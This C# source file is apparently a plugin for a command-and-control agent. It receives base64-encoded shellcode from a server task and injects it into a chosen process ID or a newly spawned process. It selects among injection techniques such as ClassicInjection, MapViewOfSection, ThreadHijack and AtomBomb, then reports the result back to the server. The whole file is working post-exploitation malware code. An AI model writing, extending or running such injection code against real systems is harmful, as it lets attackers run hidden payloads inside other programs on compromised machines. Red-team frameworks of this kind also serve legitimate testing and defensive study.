using System.Reflection;
using System.Text.Json.Serialization;
using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;

namespace Agent
{
    internal sealed class InjectShellcodeOutput
    {
        [JsonPropertyName("pid")]
        public int Pid { get; set; }

        [JsonPropertyName("commandline")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? CommandLine { get; set; }

        [JsonPropertyName("injected")]
        public bool Injected { get; set; }

        [JsonPropertyName("technique")]
        public string Technique { get; set; } = string.Empty;

        [JsonPropertyName("technique_id")]
        public int TechniqueId { get; set; }
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(InjectShellcodeOutput))]
    internal partial class InjectShellcodeJsonContext : JsonSerializerContext
    {
    }

    public class Plugin : IPlugin
    {
        public string Name => "inject-shellcode";
        private IMessageManager messageManager { get; set; }
        private IAgentConfig config { get; set; }
        private ILogger logger { get; set; }
        private ISpawner spawner { get; set; }
        private List<ITechnique> techniques = new List<ITechnique>();
        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
            this.spawner = spawner;
            this.logger = logger;
            this.config = config;
            GetTechniques();
        }

        public async Task Execute(ServerJob job)
        {
            InjectArgs? args;
            try
            {
                args = WireJson.Deserialize<InjectArgs>(job.task.parameters);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed to parse arguments: {e.Message}", "invalid_arguments");
                return;
            }

            string message = string.Empty;
            if (args is null || !args.Validate(out message))
            {
                messageManager.WriteError(job.task.id, string.IsNullOrEmpty(message) ? "Invalid arguments." : message, "invalid_arguments");
                return;
            }

            byte[] buf;
            try
            {
                buf = Convert.FromBase64String(args.asm);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed to decode payload bytes: {e.Message}", "invalid_base64");
                return;
            }

            if (buf.Length == 0)
            {
                messageManager.WriteError(job.task.id, "Empty or invalid shellcode payload.", "invalid_base64");
                return;
            }

            SpawnOptions so = args.GetSpawnOptions(job.task.id);
            try
            {
                var technique = techniques.FirstOrDefault(x => x.id == this.config.inject);
                if (technique is null)
                {
                    messageManager.WriteError(job.task.id, $"Failed to find technique '{this.config.inject}'.", "technique_not_found");
                    return;
                }

                if (!await technique.Inject(spawner, so, buf))
                {
                    messageManager.WriteError(job.task.id, "Inject failed.", "inject_failed");
                    return;
                }

                var output = new InjectShellcodeOutput
                {
                    Pid = args.pid,
                    CommandLine = string.IsNullOrEmpty(args.commandline) ? null : args.commandline,
                    Injected = true,
                    Technique = GetTechniqueName(technique.id),
                    TechniqueId = technique.id,
                };

                Dictionary<string, string> eventMap = string.IsNullOrEmpty(args.commandline)
                    ? MessageManagerExtensions.CreateEventMap("pi", $"Injected into PID {args.pid} ({output.Technique})")
                    : MessageManagerExtensions.CreateEventsMap(
                        ("pc", args.commandline, null),
                        ("pi", $"Injected into spawned process {args.commandline} ({output.Technique})", null));

                if (args.output)
                {
                    messageManager.WriteNdJson(
                        job.task.id,
                        output,
                        InjectShellcodeJsonContext.Default.InjectShellcodeOutput,
                        eventMap,
                        completed: false);
                }
                else
                {
                    messageManager.WriteJson(
                        job.task.id,
                        output,
                        InjectShellcodeJsonContext.Default.InjectShellcodeOutput,
                        eventMap,
                        completed: true);
                }
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, e.ToString(), "inject_error");
            }
        }

        private static string GetTechniqueName(int id) => id switch
        {
            1 => "ClassicInjection",
            2 => "MapViewOfSection",
            3 => "ThreadHijack",
            4 => "DeskEnum",
            98 => "Hypno",
            99 => "AtomBomb",
            _ => id.ToString(),
        };

        private void GetTechniques()
        {
            Assembly asm = Assembly.GetExecutingAssembly();
            foreach(Type t in asm.GetTypes())
            {
                if (!typeof(ITechnique).IsAssignableFrom(t))
                {
                    continue;
                }
                try
                {
                    var instance = (ITechnique)Activator.CreateInstance(t);
                    if (instance != null){
                        techniques.Add(instance);
                    }
                }
                catch
                {
                    continue;
                }
            }
        }
    }
}
